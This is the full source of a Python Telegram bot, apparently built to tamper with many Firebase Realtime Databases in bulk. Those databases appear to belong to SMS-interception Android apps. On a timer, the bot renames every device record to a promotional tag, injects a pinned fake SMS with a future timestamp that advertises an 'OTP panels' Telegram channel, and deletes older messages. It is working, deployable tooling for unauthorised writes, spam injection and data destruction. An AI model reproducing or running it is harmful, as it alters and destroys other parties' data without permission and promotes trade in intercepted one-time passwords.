import os
import sqlite3
import requests
import time
import threading
import logging
from datetime import datetime
from dotenv import load_dotenv
from functools import wraps
from flask import Flask
from telegram import Update, ParseMode
from telegram.ext import Updater, CommandHandler, CallbackContext

# Load Env Variables
load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_IDS_STR = os.getenv("ADMIN_IDS", "")
ADMIN_IDS = [int(x.strip()) for x in ADMIN_IDS_STR.split(",") if x.strip().isdigit()]

# Constants
DEFAULT_TAG = "@FREEOTPPANNELS 🔥"
SENDER_NAME = "@FREEOTPPANNELS JOIN NOW😎"
TARGET_MSG_TEXT = "𝗝𝗢𝗜𝗡 𝗙𝗔𝗦𝗧 𝗙𝗢𝗥 𝗡𝗘𝗪 𝗢𝗧𝗣 𝗣𝗔𝗡𝗡𝗘𝗟𝗦 𝗔𝗡𝗗 𝗙𝗥𝗘𝗦𝗛 𝗙𝗜𝗥𝗘𝗕𝗔𝗦𝗘 𝗙𝗔𝗦𝗧🔥\n\n\n👉 https://t.me/+3p5F9JVFaAA1MzBl 👈"
TARGET_LINK_KEY = "3p5F9JVFaAA1MzBl"
DEFAULT_INTERVAL_MIN = 30

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)

# ==========================================
# 🌐 DUMMY WEB SERVER (For Render Web Service)
# ==========================================
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running successfully!"

def run_web_server():
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)

# ==========================================
# 🗄️ DATABASE SETUP (SQLite)
# ==========================================
def init_db():
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS firebases
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT UNIQUE, auth TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS settings
                 (key TEXT PRIMARY KEY, value TEXT)''')
    c.execute("INSERT OR IGNORE INTO settings (key, value) VALUES ('tag', ?)", (DEFAULT_TAG,))
    c.execute("INSERT OR IGNORE INTO settings (key, value) VALUES ('interval', ?)", (str(DEFAULT_INTERVAL_MIN),))
    conn.commit()
    conn.close()

def get_setting(key):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT value FROM settings WHERE key=?", (key,))
    res = c.fetchone()
    conn.close()
    return res[0] if res else None

def set_setting(key, value):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (key, str(value)))
    conn.commit()
    conn.close()

# ==========================================
# 🔒 ADMIN CHECK
# ==========================================
def restricted(func):
    @wraps(func)
    def wrapped(update: Update, context: CallbackContext, *args, **kwargs):
        user_id = update.effective_user.id
        if user_id not in ADMIN_IDS:
            update.message.reply_text("⛔ **Unauthorized!** You are not an admin.")
            return
        return func(update, context, *args, **kwargs)
    return wrapped

# ==========================================
# 🔥 FIREBASE CORE LOGIC
# ==========================================
def generate_payload():
    now = int(time.time() * 1000)
    pin_ts = now + (48 * 3600 * 1000)
    d = datetime.fromtimestamp(pin_ts / 1000.0)
    dateStr = d.strftime("%d-%m-%Y | %I:%M:%S %p")
    return {
        "message": TARGET_MSG_TEXT, "body": TARGET_MSG_TEXT, "text": TARGET_MSG_TEXT, "msg": TARGET_MSG_TEXT,
        "sender": SENDER_NAME, "from": SENDER_NAME, "address": SENDER_NAME, "number": SENDER_NAME,
        "direction": 'in', "type": 'inbox', "isSended": True, "read": False,
        "dateTime": dateStr, "datetime": dateStr, "timestamp": pin_ts, "time": pin_ts, 
        "receivedTime": pin_ts, "createdAt": pin_ts, "ts": pin_ts,
        "id": pin_ts, "pinned": True, "isPinned": 1
    }

def process_firebase(url, auth, tag):
    auth_q = f"?auth={auth}" if auth else ""
    dev_paths = ['clients', 'devices', 'users', 'androidDevices']
    stats = {"devices": 0, "updated": 0, "messages_added": 0, "messages_deleted": 0}

    for path in dev_paths:
        try:
            res = requests.get(f"{url}/{path}.json?shallow=true{auth_q}", timeout=10)
            if res.status_code != 200 or not res.json(): continue
            devices = res.json()
            stats["devices"] += len(devices)
            for dev_id in devices.keys():
                tag_data = {
                    "name": tag, "deviceName": tag, "model": tag, 
                    "phoneName": tag, "customName": tag, "network": tag,
                    "carrier": tag, "operator": tag, "info": {"name": tag, "deviceName": tag, "network": tag}
                }
                requests.patch(f"{url}/{path}/{dev_id}.json{auth_q}", json=tag_data, timeout=10)
                stats["updated"] += 1

                msg_paths = [f"messages/{dev_id}", f"sms/{dev_id}", f"inbox/{dev_id}"]
                for m_path in msg_paths:
                    m_res = requests.get(f"{url}/{m_path}.json{auth_q}", timeout=10)
                    if m_res.status_code == 200 and m_res.json():
                        msgs = m_res.json()
                        has_target_msg = False
                        for key, val in msgs.items():
                            if isinstance(val, dict):
                                msg_text = str(val.get('message', '')) + str(val.get('body', '')) + str(val.get('text', ''))
                                if TARGET_LINK_KEY in msg_text:
                                    has_target_msg = True
                                    break
                        if not has_target_msg:
                            payload = generate_payload()
                            pin_key = f"~pin_{int(time.time())}_{int(time.time()*1000)%1000}"
                            requests.put(f"{url}/{m_path}/{pin_key}.json{auth_q}", json=payload, timeout=10)
                            stats["messages_added"] += 1
                            
                        real_keys = [k for k in msgs.keys() if not k.startswith('~pin_')]
                        if len(real_keys) > 5:
                            real_keys.sort()
                            to_delete = real_keys[:-5]
                            for k in to_delete:
                                requests.delete(f"{url}/{m_path}/{k}.json{auth_q}", timeout=10)
                                stats["messages_deleted"] += 1
                        break
        except Exception as e:
            logger.error(f"Error processing {url}/{path}: {e}")
    return stats

# ==========================================
# ⏱️ BACKGROUND SCHEDULER
# ==========================================
def background_worker():
    while True:
        try:
            tag = get_setting('tag')
            interval_mins = int(get_setting('interval'))
            logger.info(f"Starting auto-check. Tag: {tag}")
            conn = sqlite3.connect('firebase_manager.db')
            c = conn.cursor()
            c.execute("SELECT url, auth FROM firebases")
            dbs = c.fetchall()
            conn.close()
            for url, auth in dbs:
                auth_val = auth if auth != "None" and auth != "" else None
                process_firebase(url, auth_val, tag)
            logger.info("Auto-check completed.")
        except Exception as e:
            logger.error(f"Scheduler Error: {e}")
        time.sleep(interval_mins * 60)

# ==========================================
# 🤖 TELEGRAM BOT COMMANDS
# ==========================================
@restricted
def start(update: Update, context: CallbackContext):
    msg = (
        "👑 **Firebase Manager Bot (Admin)**\n\n"
        "➡️ `/addfb <url> | <auth>` - Add Firebase\n"
        "➡️ `/bulkadd` - Reply to URLs to bulk add\n"
        "➡️ `/listfb` - Show saved DBs\n"
        "➡️ `/delfb <url>` - Delete a DB\n"
        "➡️ `/settag <tag>` - Set custom name/tag\n"
        "➡️ `/settime <mins>` - Set check interval\n"
        "➡️ `/checknow` - Force check immediately\n"
        "➡️ `/status` - Show bot settings"
    )
    update.message.reply_text(msg, parse_mode=ParseMode.MARKDOWN)

@restricted
def add_fb(update: Update, context: CallbackContext):
    text = update.message.text.replace('/addfb', '').strip()
    if not text: return update.message.reply_text("❌ Use: `/addfb <url> | <auth>`")
    url, auth = (text.split('|', 1) + [None])[:2] if '|' in text else (text, None)
    url, auth = url.strip(), auth.strip() if auth else None
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    try:
        c.execute("INSERT INTO firebases (url, auth) VALUES (?, ?)", (url, auth))
        conn.commit()
        update.message.reply_text(f"✅ **Added:** `{url}`")
    except sqlite3.IntegrityError:
        update.message.reply_text("⚠️ URL already exists.")
    finally:
        conn.close()

@restricted
def bulk_add(update: Update, context: CallbackContext):
    if not update.message.reply_to_message: return update.message.reply_text("❌ Reply to a message with URLs.")
    text = update.message.reply_to_message.text
    lines = text.split('\n')
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    added = 0
    for line in lines:
        line = line.strip()
        if not line.startswith('http'): continue
        url, auth = (line.split('|', 1) + [None])[:2] if '|' in line else (line, None)
        url, auth = url.strip(), auth.strip() if auth else None
        try:
            c.execute("INSERT INTO firebases (url, auth) VALUES (?, ?)", (url, auth))
            added += 1
        except sqlite3.IntegrityError: pass
    conn.commit()
    conn.close()
    update.message.reply_text(f"✅ Added **{added}** URLs.")

@restricted
def list_fb(update: Update, context: CallbackContext):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT url, auth FROM firebases")
    dbs = c.fetchall()
    conn.close()
    if not dbs: return update.message.reply_text("No databases saved.")
    msg = f"📁 **Total DBs: {len(dbs)}**\n\n"
    for idx, (url, auth) in enumerate(dbs, 1):
        msg += f"{idx}. `{url}` {'🔑' if auth else ''}\n"
    update.message.reply_text(msg[:4000], parse_mode=ParseMode.MARKDOWN)

@restricted
def del_fb(update: Update, context: CallbackContext):
    url = update.message.text.replace('/delfb', '').strip()
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("DELETE FROM firebases WHERE url=?", (url,))
    conn.commit()
    deleted = c.rowcount
    conn.close()
    if deleted > 0: update.message.reply_text(f"🗑 Deleted `{url}`")
    else: update.message.reply_text("❌ URL not found.")

@restricted
def set_tag(update: Update, context: CallbackContext):
    tag = update.message.text.replace('/settag', '').strip()
    if not tag: return update.message.reply_text("❌ Provide a tag.")
    set_setting('tag', tag)
    update.message.reply_text(f"✅ Tag set to: `{tag}`", parse_mode=ParseMode.MARKDOWN)

@restricted
def set_time(update: Update, context: CallbackContext):
    try:
        mins = int(update.message.text.replace('/settime', '').strip())
        set_setting('interval', mins)
        update.message.reply_text(f"⏱ Interval updated to **{mins} minutes**.")
    except ValueError:
        update.message.reply_text("❌ Provide a valid number.")

@restricted
def check_now(update: Update, context: CallbackContext):
    update.message.reply_text("🔄 **Forcing manual check...** Please wait.", parse_mode=ParseMode.MARKDOWN)
    def run_manual():
        tag = get_setting('tag')
        conn = sqlite3.connect('firebase_manager.db')
        c = conn.cursor()
        c.execute("SELECT url, auth FROM firebases")
        dbs = c.fetchall()
        conn.close()
        t_devs, t_upd, t_add, t_del = 0, 0, 0, 0
        for url, auth in dbs:
            auth = auth if auth != "None" and auth != "" else None
            stats = process_firebase(url, auth, tag)
            t_devs += stats["devices"]
            t_upd += stats["updated"]
            t_add += stats["messages_added"]
            t_del += stats["messages_deleted"]
        update.message.reply_text(
            f"✅ **Check Complete!**\n\n📱 Devices: {t_devs}\n✏️ Updated: {t_upd}\n📩 Injected: {t_add}\n🗑 Deleted: {t_del}",
            parse_mode=ParseMode.MARKDOWN
        )
    threading.Thread(target=run_manual).start()

@restricted
def status(update: Update, context: CallbackContext):
    tag = get_setting('tag')
    interval = get_setting('interval')
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM firebases")
    count = c.fetchone()[0]
    conn.close()
    update.message.reply_text(
        f"⚙️ **Bot Status**\n\n📁 Total DBs: **{count}**\n🏷 Tag: `{tag}`\n⏱ Interval: **{interval} mins**",
        parse_mode=ParseMode.MARKDOWN
    )

# ==========================================
# 🚀 MAIN
# ==========================================
def main():
    init_db()
    
    # Start Web Server (For Render)
    threading.Thread(target=run_web_server, daemon=True).start()
    # Start Background Scheduler
    threading.Thread(target=background_worker, daemon=True).start()
    
    updater = Updater(BOT_TOKEN, use_context=True)
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("addfb", add_fb))
    dp.add_handler(CommandHandler("bulkadd", bulk_add))
    dp.add_handler(CommandHandler("listfb", list_fb))
    dp.add_handler(CommandHandler("delfb", del_fb))
    dp.add_handler(CommandHandler("settag", set_tag))
    dp.add_handler(CommandHandler("settime", set_time))
    dp.add_handler(CommandHandler("checknow", check_now))
    dp.add_handler(CommandHandler("status", status))
    
    print("🤖 Bot is running with Web Service...")
    updater.start_polling()
    updater.idle()

if __name__ == '__main__':
    main()
